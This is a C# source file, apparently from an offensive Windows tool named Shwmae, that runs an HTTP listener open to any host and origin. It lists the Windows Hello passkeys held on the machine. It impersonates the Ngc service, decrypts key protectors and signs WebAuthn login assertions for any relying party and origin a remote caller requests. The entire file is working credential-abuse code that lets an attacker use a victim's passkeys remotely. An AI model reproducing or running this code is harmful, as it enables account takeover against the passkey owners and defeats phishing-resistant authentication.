using System;
using System.Collections.Generic;
using System.Dynamic;
using System.IO;
using System.Linq;
using System.Net;
using System.Security.Cryptography;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using System.Threading.Tasks;
using Asn1;
using DPAPI;
using Newtonsoft.Json;
using Newtonsoft.Json.Serialization;
using Shwmae.Fido2;
using Shwmae.Ngc.ESS;
using Shwmae.Ngc.ESS.Authentication;
using Shwmae.Ngc.Interface;
using Shwmae.Ngc.Interface.Keys;
using Shwmae.Ngc.Interface.Protectors;
using Shwmae.Ngc.Original.Keys;
using Shwmae.Vault;

namespace Shwmae {
    public class WebAuthnHttpListener {

        private HttpListener listener;
        const int DefaultTimeout = 60 * 5; // 5 mins (in seconds)
        TaskCompletionSource<string> source = new TaskCompletionSource<string>();
        Dictionary<Regex, Func<HttpListenerRequest, HttpListenerResponse, Task>> handlers;
        int port;
        public IEnumerable<NgcContainerGeneric> Containers;
        public DecryptedCredential[] DecryptedCredentials;
        public BaseOptions BaseOptions;
        public IMasterKeyProvider MasterKeyProvider;
        internal IProtectorAuthenticator ProtectorAuthenticator;
        static readonly char[] padding = { '=' };

        public WebAuthnHttpListener(int port) {
            handlers = new Dictionary<Regex, Func<HttpListenerRequest, HttpListenerResponse, Task>> {
                {new Regex("/challenge"), new Func<HttpListenerRequest, HttpListenerResponse, Task>(HandleChallenge) },
                {new Regex("/keys"), new Func<HttpListenerRequest, HttpListenerResponse, Task>(HandleKeys) }
            };
            this.port = port;
        }

        public void Start() {
            listener = new HttpListener();
            listener.Prefixes.Add("http://*:" + port.ToString() + "/shwmae/"); 
            listener.Start();
            Receive();
        }

        public void Stop() {
            listener.Stop();
        }

        public Task<string> WaitForCallbackAsync(int timeoutInSeconds = DefaultTimeout) {
            Task.Run(async () => {
                await Task.Delay(timeoutInSeconds * 1000);
                source.TrySetCanceled();
            });

            return source.Task;
        }

#pragma warning disable CS1998 // Async method lacks 'await' operators and will run synchronously
        async Task OkEmpty(HttpListenerRequest request, HttpListenerResponse response) {
            response.StatusCode = 200;
        }

        async Task NotFound(HttpListenerRequest request, HttpListenerResponse response) {
            response.StatusCode = 404;
        }
#pragma warning restore CS1998 // Async method lacks 'await' operators and will run synchronously
        async Task HandleKeys(HttpListenerRequest request, HttpListenerResponse response) {

            var results = new List<dynamic>();

            using (var ctx = Utils.Impersonate("Ngc")) {
                var passKeys = Containers
                    .SelectMany(c => c.Keys.OfType<IPassKey>())
                    .Where(key => key.CredentialId?.Length > 0);
                    
                foreach (var passKey in passKeys) {

                    var passKeyObj = (dynamic)new ExpandoObject();

                    passKeyObj.RpId = passKey.RpId;
                    passKeyObj.Username = passKey.UserName;
                    passKeyObj.DisplayName = passKey.DisplayName;
                    passKeyObj.CredentialId = Utils.Base64Url(passKey.CredentialId);
                    passKeyObj.SignCount = passKey.SignCount;

                    results.Add(passKeyObj);
                }                                           
            }

            var responseBody = Encoding.UTF8.GetBytes(JsonConvert.SerializeObject(results,
                new JsonSerializerSettings {
                    ContractResolver = new CamelCasePropertyNamesContractResolver()
                }));

            response.ContentType = "application/json";
            response.StatusCode = 200;
            response.ContentLength64 = responseBody.Length;
            await response.OutputStream.WriteAsync(responseBody, 0, responseBody.Length);
        }

        async Task HandleChallenge(HttpListenerRequest request, HttpListenerResponse response) {

            var body = await new StreamReader(request.InputStream).ReadToEndAsync();
            var signedAssertions = new List<PublicKeyCredential>();
            dynamic assertionRequestObj = JsonConvert.DeserializeObject(body);

            var assertionRequest = assertionRequestObj.options;
            var origin = assertionRequestObj.origin.ToString();
            var selectedCredentialId = assertionRequestObj.credentialId == null
                ? null
                : assertionRequestObj.credentialId.ToString();

            if (assertionRequest.publicKey != null) {

                var rpId = assertionRequest.publicKey.rpId.ToString();

                Console.WriteLine($"[=] Incoming WebAuthn assertion request for RpId {rpId}");

                using (var ctx = Utils.Impersonate("Ngc")) {
                    var fidoContainers = Containers
                        .Where(c => c.Keys.OfType<IPassKey>().Any(pk =>
                            string.Equals(pk.RpId, rpId, StringComparison.OrdinalIgnoreCase) &&
                            pk.CredentialId?.Length > 0 &&
                            (selectedCredentialId == null ||
                                Utils.Base64Url(pk.CredentialId) == selectedCredentialId)));
                                         
                    if (fidoContainers.Any()) {
                        
                        foreach (var fidoContainer in fidoContainers) {

                            var protector = AuthenticateContainer(fidoContainer);

                            if (protector != null) {
                                var keys = fidoContainer.Keys.OfType<IPassKey>()
                                    .Where(key => string.Equals(key.RpId, rpId, StringComparison.OrdinalIgnoreCase) &&
                                        key.CredentialId?.Length > 0)
                                    .Where(key => selectedCredentialId == null ||
                                        Utils.Base64Url(key.CredentialId) == selectedCredentialId);

                                foreach (var key in keys) {
                                    try {
                                        var assertion = key.SignAssertion(
                                            Utils.Base64Url(assertionRequest.publicKey.challenge.ToString()),
                                            origin);
                                        signedAssertions.Add(assertion);
                                        Console.WriteLine($"[+] Created WebAuthn assertion for RpId {rpId} with user id {key.UserName} under Windows account {fidoContainer.Sid.Name}");
                                    } catch (Exception exception) {
                                        Console.WriteLine($"[!] Failed to create WebAuthn assertion for {key.UserName}: {exception.Message}");
                                        if (BaseOptions?.Verbose == true)
                                            Console.WriteLine(exception);
                                    }
                                }

                            } else {
                                Console.WriteLine($"[!] Found credentials available for RpId {rpId} for user account {fidoContainer.Sid.Name}, but no protector could be decrypted");
                            }
                        }

                    } else {
                        Console.WriteLine($"[=] No credentials found for RpId {rpId}");
                    }
                }                                                                    
            }

            var responseBody = Encoding.UTF8.GetBytes(JsonConvert.SerializeObject(signedAssertions,
                new JsonSerializerSettings {
                    ContractResolver = new CamelCasePropertyNamesContractResolver()
                }));

            response.ContentType = "application/json";
            response.StatusCode = 200;
            response.ContentLength64 = responseBody.Length;
            await response.OutputStream.WriteAsync(responseBody,0, responseBody.Length);                           
        }

        INgcProtector AuthenticateContainer(NgcContainerGeneric container) {
            if (container is NgcContainerESS essContainer &&
                container.Options.NgcIsoClient != null) {
                return essContainer.GetFirstDecryptedProtector(ProtectorAuthenticator);
            }
            return container.GetFirstDecryptedProtector();
        }

        void Receive() {
            listener.BeginGetContext(new AsyncCallback(ListenerCallback), listener);
        }

        async void ListenerCallback(IAsyncResult result) {
            if (listener.IsListening) {

                var context = listener.EndGetContext(result);
                var request = context.Request;
                var response = context.Response;

                response.AppendHeader("Access-Control-Allow-Origin", "*");
                response.AppendHeader("Access-Control-Allow-Methods", "*");
                response.AppendHeader("Access-Control-Allow-Headers", "content-type");

                if (BaseOptions?.Verbose == true)
                    Console.WriteLine($"[=] {request.HttpMethod} {request.Url.PathAndQuery}");
                response.ContentLength64 = 0;

                if (request.HttpMethod == "OPTIONS" && handlers.Any(kvp => kvp.Key.Match(request.Url.PathAndQuery).Success)) {
                    response.StatusCode = 204;
                } else {

                    var handler = handlers.Where(kvp => kvp.Key.Match(request.Url.PathAndQuery).Success).FirstOrDefault();

                    if (handler.Equals(default(KeyValuePair<Regex, Func<HttpListenerRequest, HttpListenerResponse, Task>>))) {
                        await NotFound(request, response);
                    } else {
                        await handler.Value(request, response);
                    }
                }

                response.Close();
                Receive();
            }
        }     
    }
}

